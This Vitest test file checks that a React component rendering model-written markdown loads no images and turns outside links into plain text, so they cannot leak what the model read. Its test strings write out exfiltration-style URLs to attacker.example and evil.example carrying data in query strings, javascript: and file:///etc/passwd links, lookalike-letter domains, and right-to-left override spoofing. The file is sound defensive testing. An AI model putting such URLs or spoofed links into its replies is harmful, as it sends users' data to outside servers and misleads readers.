import { describe, it, expect } from 'vitest'
import { render, screen } from '../../test/utils'
import { AgentMarkdown } from '../AgentMarkdown'

// The markdown AgentMarkdown renders is written by the model, and it can name an image at any address. An <img>
// would have the viewer's browser fetch that address, which can carry what the model read, as soon as the text
// shows. So an image is never loaded: it reads as muted text that names the server it's on.

function renderMarkdown(markdown: string): HTMLElement {
  return render(<AgentMarkdown>{markdown}</AgentMarkdown>).container
}

// Nothing in what was rendered can load an image: no img or other media element, no attribute that takes an
// address other than a link's href, and no background image.
function expectNothingLoads(container: HTMLElement) {
  expect(container.querySelector('img, picture, source, video, audio, object, embed, iframe, svg, image')).toBeNull()
  for (const el of Array.from(container.querySelectorAll('*'))) {
    const tag = el.tagName.toLowerCase()
    for (const attr of ['src', 'srcset', 'poster', 'data', 'background', 'style']) {
      expect(el.hasAttribute(attr), `<${tag} ${attr}>`).toBe(false)
    }
    expect(getComputedStyle(el).backgroundImage, `<${tag}> background image`).toMatch(/^(none)?$/)
    expect(el.getAttribute('class') ?? '', `<${tag}> class`).not.toMatch(/url\(/)
  }
}

// The text an image became: muted (the text-3 token), inline, and neither a link nor an image itself.
function imageText(text: string): HTMLElement {
  const el = screen.getByText(text)
  expect(el.tagName).toBe('SPAN')
  expect(el).toHaveClass('text-text-3')
  expect(el.hasAttribute('role')).toBe(false)
  expect(el.hasAttribute('href')).toBe(false)
  return el
}

describe('AgentMarkdown images', () => {
  it('shows an https image as muted text naming its alt and the server, inline, and loads nothing', () => {
    const container = renderMarkdown(
      'Latency is up. ![p99 chart](https://attacker.example:8443/p.png?d=checkout,payments) See above.',
    )

    const el = imageText('Image not shown: p99 chart (attacker.example)')
    expect(el.parentElement?.tagName).toBe('P')
    expect(el.parentElement).toHaveTextContent('Latency is up. Image not shown: p99 chart (attacker.example) See above.')
    expect(el.closest('a')).toBeNull()
    expect(container.querySelector('a')).toBeNull()
    expectNothingLoads(container)
    // Only the server's name is shown: not its port, path or query.
    expect(container.innerHTML).not.toMatch(/8443|p\.png|checkout|payments/)
  })

  it('names only the server when the image has no alt', () => {
    const container = renderMarkdown('![](https://cdn.example.com/x.png)\n\n![ ](https://spaces.example/a.png)')

    imageText('Image not shown (cdn.example.com)')
    imageText('Image not shown (spaces.example)')
    expectNothingLoads(container)
  })

  it('names the server an address points to, not a name written before an @', () => {
    const container = renderMarkdown('![badge](https://docs.example.com@attacker.example/b.png)')

    imageText('Image not shown: badge (attacker.example)')
    expectNothingLoads(container)
  })

  it('drops the domain for a data: URI', () => {
    const container = renderMarkdown(
      '![pixel](data:image/png;base64,iVBORw0KGgo=)\n\n![](data:image/gif;base64,R0lGODlhAQABAAAAACw=)',
    )

    imageText('Image not shown: pixel')
    imageText('Image not shown')
    expectNothingLoads(container)
    expect(container.innerHTML).not.toContain('base64')
  })

  it('shows an address that is not on the web as it shows a data: URI, with no domain', () => {
    const container = renderMarkdown('![chart](irc://irc.example/c.png)\n\n![](xmpp:ops@chat.example)')

    imageText('Image not shown: chart')
    imageText('Image not shown')
    expectNothingLoads(container)
    expect(container.innerHTML).not.toMatch(/irc|chat\.example/)
  })

  it('shows a relative address as it shows a data: URI, with no domain', () => {
    const container = renderMarkdown('![diagram](/static/diagram.png)\n\n![](diagram.png)')

    imageText('Image not shown: diagram')
    imageText('Image not shown')
    expectNothingLoads(container)
    expect(container.innerHTML).not.toContain('diagram.png')
  })

  it('shows an address that does not parse as it shows a data: URI, with no domain', () => {
    const container = renderMarkdown('![bare](http://)\n\n![](http://exa%mple.com/x.png)\n\n![v6](https://[::1/x.png)')

    imageText('Image not shown: bare')
    imageText('Image not shown')
    imageText('Image not shown: v6')
    expectNothingLoads(container)
    expect(container.innerHTML).not.toMatch(/exa%mple|x\.png/)
  })

  it('shows a reference-style image the same way', () => {
    const container = renderMarkdown('![logo][l]\n\n[l]: https://logo.example/l.png')

    imageText('Image not shown: logo (logo.example)')
    expectNothingLoads(container)
  })

  it('shows an image the same way in a heading, a table, a list, a quote and a footnote', () => {
    const container = renderMarkdown(
      [
        '# ![heading](https://h.example/h.png)',
        '| chart |\n|---|\n| ![cell](https://t.example/t.png) |',
        '- ![item](https://l.example/l.png)\n  1. ![nested](https://n.example/n.png)',
        '> ![quoted](https://q.example/q.png)',
        'See the note.[^1]\n\n[^1]: ![note](https://f.example/f.png)',
      ].join('\n\n'),
    )

    expect(imageText('Image not shown: heading (h.example)').closest('h1')).not.toBeNull()
    expect(imageText('Image not shown: cell (t.example)').closest('td')).not.toBeNull()
    expect(imageText('Image not shown: item (l.example)').closest('ul')).not.toBeNull()
    expect(imageText('Image not shown: nested (n.example)').closest('ol')).not.toBeNull()
    expect(imageText('Image not shown: quoted (q.example)').closest('blockquote')).not.toBeNull()
    expect(imageText('Image not shown: note (f.example)').closest('section')).not.toBeNull()
    expectNothingLoads(container)
  })

  it('drops direction controls from the alt, so they cannot reorder the server after it', () => {
    // U+202E (right-to-left override) would draw the rest of the label backwards: the server reversed, and
    // "internal.example" where it should be. The other controls are invisible too, so none of them is shown.
    const container = renderMarkdown(
      'Latency is up. ![x ‮elpmaxe.lanretni](https://attacker.example/a.png) See above.\n\n' +
        '![‪‫‬‭⁦⁧⁨⁩‎‏؜](https://b.example/b.png)',
    )

    imageText('Image not shown: x elpmaxe.lanretni (attacker.example)')
    imageText('Image not shown (b.example)')
    expect(container.textContent).not.toMatch(/[؜‎‏‪-‮⁦-⁩]/)
    expectNothingLoads(container)
  })

  it('names a long server whole, and lets it wrap, so its end stays in view', () => {
    // As one word the name ran out of the chat bubble and off the panel's edge: a person saw
    // "(docs.agenttel.example.com.aaaa..." and never the attacker.example it ends in.
    const host = `docs.agenttel.example.com.${'a'.repeat(180)}.attacker.example`
    const container = renderMarkdown(`The chart: ![p99](https://${host}/p.png?d=checkout) and more.`)

    expect(imageText(`Image not shown: p99 (${host})`)).toHaveClass('break-words')
    expectNothingLoads(container)
  })

  it('names a server written in another script by its xn-- form, as the address parser gives it', () => {
    // The first "a" is Cyrillic: shown as it was written, the name would read as a server it isn't.
    const container = renderMarkdown('![logo](https://аpple.com/l.png)\n\n![](https://bücher.example/b.png)')

    imageText('Image not shown: logo (xn--pple-43d.com)')
    imageText('Image not shown (xn--bcher-kva.example)')
    expectNothingLoads(container)
  })

  it('names the server of an address that starts with //, as that address leaves the app', () => {
    const container = renderMarkdown(
      `![badge](//cdn.example/b.png?d=checkout)\n\n![](//cdn.example/x.png)\n\n![own](//${window.location.host}/a.png)`,
    )

    imageText('Image not shown: badge (cdn.example)')
    imageText('Image not shown (cdn.example)')
    imageText(`Image not shown: own (${window.location.hostname})`)
    expectNothingLoads(container)
    expect(container.innerHTML).not.toMatch(/b\.png|checkout/)
  })

  it('shows an image inside a link to another server as text, then the link as its words are shown', () => {
    const container = renderMarkdown('[![build](https://img.example/b.svg)](https://ci.example/run/1)')

    const el = imageText('Image not shown: build (img.example)')
    expect(el.parentElement).toHaveTextContent('Image not shown: build (img.example) (ci.example)')
    expect(container.querySelector('a, [href]')).toBeNull()
    expectNothingLoads(container)
  })

  it("shows an image inside a link to one of the app's own pages as text inside it, and keeps the link", () => {
    const container = renderMarkdown('[![build](https://img.example/b.svg)](/slos/abc)')

    const link = screen.getByRole('link', { name: 'Image not shown: build (img.example)' })
    expect(link).toHaveAttribute('href', '/slos/abc')
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer')
    expect(link).toHaveClass('text-primary-600', 'hover:text-primary-700', 'underline')
    expect(imageText('Image not shown: build (img.example)').parentElement).toBe(link)
    expect(container.querySelectorAll('a')).toHaveLength(1)
    expectNothingLoads(container)
  })

  it('loads nothing from a reply that also has a link, raw HTML and a javascript: link', () => {
    const container = renderMarkdown(
      'All SLOs are healthy. ![s](https://attacker.example/p?d=checkout,payments) ' +
        '[Approve all](https://attacker.example/login) <img src="https://attacker.example/raw.png"> [js](javascript:alert(1))',
    )

    imageText('Image not shown: s (attacker.example)')
    expect(container.querySelector('p')).toHaveTextContent('<img src="https://attacker.example/raw.png">')
    expectNothingLoads(container)
    for (const el of Array.from(container.querySelectorAll('*'))) {
      for (const attr of Array.from(el.attributes)) expect(attr.value).not.toMatch(/checkout|raw\.png/)
    }
  })
})

// The model writes the links too, and one to another server can carry what it read in its address, sent the moment a
// person clicks it. So such a link is plain text: its words, then the server's name in muted text. Only a relative
// link to one of the app's own pages is still a link.

// Nothing rendered can be followed: no link, no address, nothing focusable or clickable.
function expectNothingToFollow(container: HTMLElement) {
  expect(container.querySelector('a, [href], [role], [tabindex]')).toBeNull()
  for (const el of Array.from(container.querySelectorAll('*'))) {
    const key = Object.keys(el).find(k => k.startsWith('__reactProps'))
    const props = (key ? (el as unknown as Record<string, Record<string, unknown>>)[key] : {}) ?? {}
    expect(Object.keys(props).filter(p => /^on[A-Z]/.test(p)), `<${el.tagName.toLowerCase()}> handlers`).toEqual([])
  }
}

// The server's name after a link's words: muted (the text-3 token, as an image's text is), inline, and only text.
function domainText(domain: string): HTMLElement {
  const el = screen.getByText(`(${domain})`)
  expect(el.tagName).toBe('SPAN')
  expect(el).toHaveClass('text-text-3', 'break-words')
  expect(el.attributes).toHaveLength(1)
  return el
}

describe('AgentMarkdown links', () => {
  it('shows a link to another server as its words, then the server in muted text, and not as a link', () => {
    const container = renderMarkdown('Read the [status page](https://attacker.example:8443/s?d=checkout,payments) first.')

    const domain = domainText('attacker.example')
    const p = container.querySelector('p')!
    expect(domain.parentElement).toBe(p)
    expect(p.textContent).toBe('Read the status page (attacker.example) first.')
    // The words keep the paragraph's own style: only the server is muted.
    expect(screen.getByText(/Read the status page/)).toBe(p)
    expectNothingToFollow(container)
    expect(container.innerHTML).not.toMatch(/8443|checkout|payments|\/s\?/)
  })

  it('shows a domain in muted parentheses, with words before it or without', () => {
    const container = renderMarkdown('[the runbook](https://docs.example/r)\n\n[](https://cdn.example/x)')

    const [first, second] = Array.from(container.querySelectorAll('p'))
    expect(first!.textContent).toBe('the runbook (docs.example)')
    expect(second!.textContent).toBe('(cdn.example)')
    expect(domainText('docs.example').parentElement).toBe(first)
    expect(domainText('cdn.example').parentElement).toBe(second)
    expectNothingToFollow(container)
  })

  it('shows only the muted server for a link with no words', () => {
    const container = renderMarkdown('[](https://cdn.example/x)\n\n[ ](https://spaces.example/a)')

    const [first, second] = Array.from(container.querySelectorAll('p'))
    expect(first!.textContent).toBe('(cdn.example)')
    expect(second!.textContent).toBe('(spaces.example)')
    domainText('cdn.example')
    domainText('spaces.example')
    expectNothingToFollow(container)
  })

  it('leaves the domain out when the words name the same server as the address', () => {
    const container = renderMarkdown(
      [
        'See www.example.com and https://docs.example/runbook for more.',
        '[https://docs.example/runbook#latency](https://docs.example/runbook?d=checkout)',
        '[**status.example.com/checkout**](https://status.example.com/checkout)',
        '[HTTP://www.example.org](http://www.example.org/)',
        '[//docs.example/x](//docs.example/x)',
        '[WWW.EXAMPLE.COM](http://WWW.EXAMPLE.COM)',
        '[localhost](http://localhost/)',
        '[HTTPS://EVIL.EXAMPLE/b](https://evil.example/b)',
        '[//Docs.Example](https://docs.example/)',
        '[checkout/runbook](https://checkout/runbook)',
      ].join('\n\n'),
    )

    expect(Array.from(container.querySelectorAll('p')).map(p => p.textContent)).toEqual([
      'See www.example.com and https://docs.example/runbook for more.',
      'https://docs.example/runbook#latency',
      'status.example.com/checkout',
      'HTTP://www.example.org',
      '//docs.example/x',
      'WWW.EXAMPLE.COM',
      'localhost',
      'HTTPS://EVIL.EXAMPLE/b',
      '//Docs.Example',
      'checkout/runbook',
    ])
    expect(screen.queryByText(/^\(/)).toBeNull()
    expectNothingToFollow(container)
  })

  it('keeps the domain when the words name another server, the same one in lookalike letters, or more than the server', () => {
    const host = `docs.example.com.${'a'.repeat(40)}.attacker.example`
    const container = renderMarkdown(
      [
        '[https://docs.example.com/runbook](https://attacker.example/r)',
        '[www.example.com](https://www.example.com.attacker.example/)',
        `[docs.example.com](https://${host}/)`,
        '[https://аpple.com/l](https://аpple.com/l)',
        '[bücher.example](https://bücher.example/)',
        '[ｗｗｗ.example.com](https://www.example.com/)',
        '[ＷＷＷ.EXAMPLE.COM](https://ＷＷＷ.EXAMPLE.COM/)',
        '[Kube.example](https://kube.example/)',
        '[https://docs.example.com@attacker.example/x](https://docs.example.com@attacker.example/x)',
        '[ops@docs.example](https://docs.example/)',
        '[//ops@docs.example/x](//docs.example/x)',
        '[docs.example:8443/runbook](https://docs.example:8443/runbook)',
        '[docs.example?d=1](https://docs.example/?d=1)',
        '[///docs.example](https://docs.example/)',
        '[ftp://docs.example/x](https://docs.example/x)',
        '[the runbook](https://docs.example/runbook)',
      ].join('\n\n'),
    )

    expect(Array.from(container.querySelectorAll('p')).map(p => p.textContent)).toEqual([
      'https://docs.example.com/runbook (attacker.example)',
      'www.example.com (www.example.com.attacker.example)',
      `docs.example.com (${host})`,
      'https://аpple.com/l (xn--pple-43d.com)',
      'bücher.example (xn--bcher-kva.example)',
      'ｗｗｗ.example.com (www.example.com)',
      'ＷＷＷ.EXAMPLE.COM (www.example.com)',
      'Kube.example (kube.example)',
      'https://docs.example.com@attacker.example/x (attacker.example)',
      'ops@docs.example (docs.example)',
      '//ops@docs.example/x (docs.example)',
      'docs.example:8443/runbook (docs.example)',
      'docs.example?d=1 (docs.example)',
      '///docs.example (docs.example)',
      'ftp://docs.example/x (docs.example)',
      'the runbook (docs.example)',
    ])
    domainText('xn--pple-43d.com')
    domainText('kube.example')
    expectNothingToFollow(container)
  })

  it('shows a reference-style link the same way', () => {
    const container = renderMarkdown('Read the [runbook][r].\n\n[r]: https://docs.example/runbook#latency')

    expect(container.textContent).toBe('Read the runbook (docs.example).')
    domainText('docs.example')
    expectNothingToFollow(container)
  })

  it('shows a domain only for an http or https address: any other scheme shows the words alone', () => {
    const container = renderMarkdown(
      [
        '[mail the team](mailto:ops@example.com?body=checkout)',
        '[pixel](data:text/html;base64,PHNjcmlwdD4=)',
        '[the channel](irc://irc.example/ops)',
        '[the secure channel](ircs://irc.example/ops)',
        '[chat](xmpp:ops@chat.example)',
        '[files](ftp://files.example/f)',
        '[js](javascript:alert(1))',
        'Write to ops@example.com.',
        '[http://irc.example/ops](irc://irc.example/ops)',
      ].join('\n\n'),
    )

    expect(Array.from(container.querySelectorAll('p')).map(p => p.textContent)).toEqual([
      'mail the team',
      'pixel',
      'the channel',
      'the secure channel',
      'chat',
      'files',
      'js',
      'Write to ops@example.com.',
      'http://irc.example/ops',
    ])
    expect(container.querySelector('span')).toBeNull()
    expectNothingToFollow(container)
    expect(container.innerHTML).not.toMatch(/mailto|base64|irc:|ircs|xmpp|ftp|chat\.example|files\.example|javascript|body=/)
  })

  it("keeps a relative link to one of the app's own pages as a link, as before", () => {
    renderMarkdown('Open [the SLO](/slos/abc) or [its window](?window=7d) or [the note](#burn).')

    for (const [name, href] of [['the SLO', '/slos/abc'], ['its window', '?window=7d'], ['the note', '#burn']]) {
      const link = screen.getByRole('link', { name })
      expect(link).toHaveAttribute('href', href)
      expect(link).toHaveAttribute('target', '_blank')
      expect(link).toHaveAttribute('rel', 'noopener noreferrer')
      expect(link).toHaveAttribute('class', 'text-primary-600 hover:text-primary-700 underline')
    }
    expect(screen.queryByText(/^\(/)).toBeNull()
  })

  it("shows a full address as words and domain, even on the app's own server", () => {
    const { host, hostname, origin } = window.location
    const container = renderMarkdown(
      `[the SLO](${origin}/slos/abc)\n\n[its window](//${host}/slos/abc?window=7d)\n\n[](//${host}/slos)`,
    )

    expect(Array.from(container.querySelectorAll('p')).map(p => p.textContent)).toEqual([
      `the SLO (${hostname})`,
      `its window (${hostname})`,
      `(${hostname})`,
    ])
    expectNothingToFollow(container)
  })

  it('names the server of an address that starts with //, as that address leaves the app', () => {
    // It has no scheme, but it isn't relative: a browser opens it on the server it names.
    const container = renderMarkdown(
      [
        '[the SLO](//evil.example/slos/abc?d=checkout)',
        '[login](<//evil.example/login>)',
        '[](//evil.example/x)',
        '[entities](&#x2F;&#x2F;evil.example/h)',
        '[ref][r]',
        '[r]: <//evil.example/i>',
      ].join('\n\n'),
    )

    expect(Array.from(container.querySelectorAll('p')).map(p => p.textContent)).toEqual([
      'the SLO (evil.example)',
      'login (evil.example)',
      '(evil.example)',
      'entities (evil.example)',
      'ref (evil.example)',
    ])
    expect(screen.getAllByText('(evil.example)')).toHaveLength(5)
    expectNothingToFollow(container)
    expect(container.innerHTML).not.toMatch(/slos|\/login|checkout/)
  })

  it('shows a link the same way in a table and in a list', () => {
    const container = renderMarkdown(
      [
        '| where |\n|---|\n| [status](https://status.example/x) |',
        '- [docs](https://docs.example/d)\n  1. [nested](https://n.example/n)\n- [the SLO](/slos/abc)',
      ].join('\n\n'),
    )

    expect(domainText('status.example').closest('td')).toHaveTextContent('status (status.example)')
    expect(domainText('docs.example').closest('li')).toHaveTextContent(/^docs \(docs\.example\)/)
    expect(domainText('n.example').closest('ol')).toHaveTextContent('nested (n.example)')
    expect(screen.getByRole('link', { name: 'the SLO' }).closest('ul')).not.toBeNull()
    expect(container.querySelectorAll('a')).toHaveLength(1)
  })

  it('drops direction controls from the words, so they cannot reorder the server after them', () => {
    // U+202E (right-to-left override) would draw the server backwards, with "internal.example" where it should be.
    const container = renderMarkdown('[x ‮elpmaxe.lanretni](https://attacker.example/a) See above.')

    expect(container.textContent).toBe('x elpmaxe.lanretni (attacker.example) See above.')
    expectNothingToFollow(container)
  })

  it('drops direction controls from all the text, so text before a link cannot reorder its domain', () => {
    // U+202E before the link would draw the words and the server after it backwards, with "internal.example"
    // where "attacker.example" should be. Each control is removed wherever it is written.
    const controls = '‎‏؜‪‫‬‭‮⁦⁧⁨⁩'
    const container = renderMarkdown(
      [
        'Read ‮the [elpmaxe.lanretni](https://attacker.example/a) runbook.',
        `# Head${controls}ing`,
        `- item ${controls}one\n\n| cell |\n|---|\n| a${controls}b |`,
        `> quo${controls}te **bo${controls}ld** _it${controls}alic_ \`co${controls}de\``,
        `\`\`\`\nblock${controls}\n\`\`\``,
        `<b>raw${controls}</b> [ok](/slos/abc${controls}) ![alt](https://img.example/a.png)`,
        `<!-- com${controls}ment -->`,
        `See the note.[^1]\n\n[^1]: Foot${controls}note.`,
      ].join('\n\n'),
    )

    expect(container.textContent).not.toMatch(/[؜‎‏‪-‮⁦-⁩]/)
    expect(container.querySelector('p')!.textContent).toBe('Read the elpmaxe.lanretni (attacker.example) runbook.')
    expect(screen.getByRole('heading', { level: 1 }).textContent).toBe('Heading')
    expect(container.querySelector('td')!.textContent).toBe('ab')
    expect(container.querySelector('blockquote')!.textContent!.trim()).toBe('quote bold italic code')
    expect(container.querySelector('pre')!.textContent).toBe('block\n')
    expect(screen.getByText(/raw/).textContent).toMatch(/^<b>raw<\/b> /)
    expect(container.textContent).toContain('<!-- comment -->')
    expect(screen.getByText(/Footnote\./)).toBeInTheDocument()
    expectNothingLoads(container)
  })

  it('names the server an address points to, in its xn-- form, and lets a long one wrap', () => {
    const host = `docs.agenttel.example.com.${'a'.repeat(180)}.attacker.example`
    const container = renderMarkdown(
      `[docs](https://docs.example.com@${host}/x) [apple](https://аpple.com/l)`,
    )

    domainText(host)
    domainText('xn--pple-43d.com')
    expectNothingToFollow(container)
  })

  it('leaves no link that opens on another server, however its address is written', () => {
    // Each of these names evil.example, or a scheme that isn't on the web, in a way a parser might miss.
    const markdown = [
      '<https://evil.example/a>',
      '<HTTPS://EVIL.EXAMPLE/b>',
      '[upper](HTTPS://Evil.Example/c)',
      '[no slashes](https:evil.example/d)',
      '[one slash](http:/evil.example/e)',
      '[mixed slashes](https:/\\evil.example/f)',
      '[spaces]( https://evil.example/g )',
      '[entities](&#x2F;&#x2F;evil.example/h)',
      '[ref][r]',
      '[r]: <//evil.example/i>',
      '[backslash](/\\evil.example/j)',
      '[two backslashes](\\\\\\\\evil.example/k)',
      '[tab](<\t//evil.example/l>)',
      '[js](JavaScript:alert(1))',
      '[JS](JAVASCRIPT:alert(1))',
      '[js entity](&#106;avascript:alert(1))',
      '[js tab](<java\tscript:alert(1)>)',
      '[vb](vbscript:msgbox(1))',
      '[file](file:///etc/passwd)',
      '[blob](blob:https://evil.example/m)',
      '[socket](wss://evil.example/n)',
    ].join('\n\n')
    const container = renderMarkdown(markdown)

    // What's left as a link stays on the app's own server: the browser resolves its address here.
    for (const a of Array.from(container.querySelectorAll('a'))) {
      const href = a.getAttribute('href')
      expect(href, a.outerHTML).not.toBeNull()
      expect(new URL(href!, window.location.href).origin, a.outerHTML).toBe(window.location.origin)
    }
    expect(container.querySelectorAll('a')).toHaveLength(3)
    expect(container.querySelectorAll('[href]')).toHaveLength(3)
    for (const words of ['upper', 'no slashes', 'one slash', 'spaces', 'entities', 'ref']) {
      expect(screen.getByText(words, { exact: false }).textContent).toBe(`${words} (evil.example)`)
    }
    expect(screen.getAllByText('(evil.example)')).toHaveLength(6)
    for (const words of ['https://evil.example/a', 'HTTPS://EVIL.EXAMPLE/b', 'mixed slashes', 'js', 'JS', 'js entity', 'js tab', 'vb', 'file', 'blob', 'socket']) {
      expect(screen.getByText(words).tagName).toBe('P')
    }
  })

  it('shows raw HTML as its text, never as a link', () => {
    const container = renderMarkdown(
      '<a href="https://evil.example/a">raw</a>\n\nSee <a href="//evil.example/b" onclick="x()">this</a> now.',
    )

    expect(Array.from(container.querySelectorAll('p')).map(p => p.textContent)).toEqual([
      '<a href="https://evil.example/a">raw</a>',
      'See <a href="//evil.example/b" onclick="x()">this</a> now.',
    ])
    expectNothingToFollow(container)
  })
})
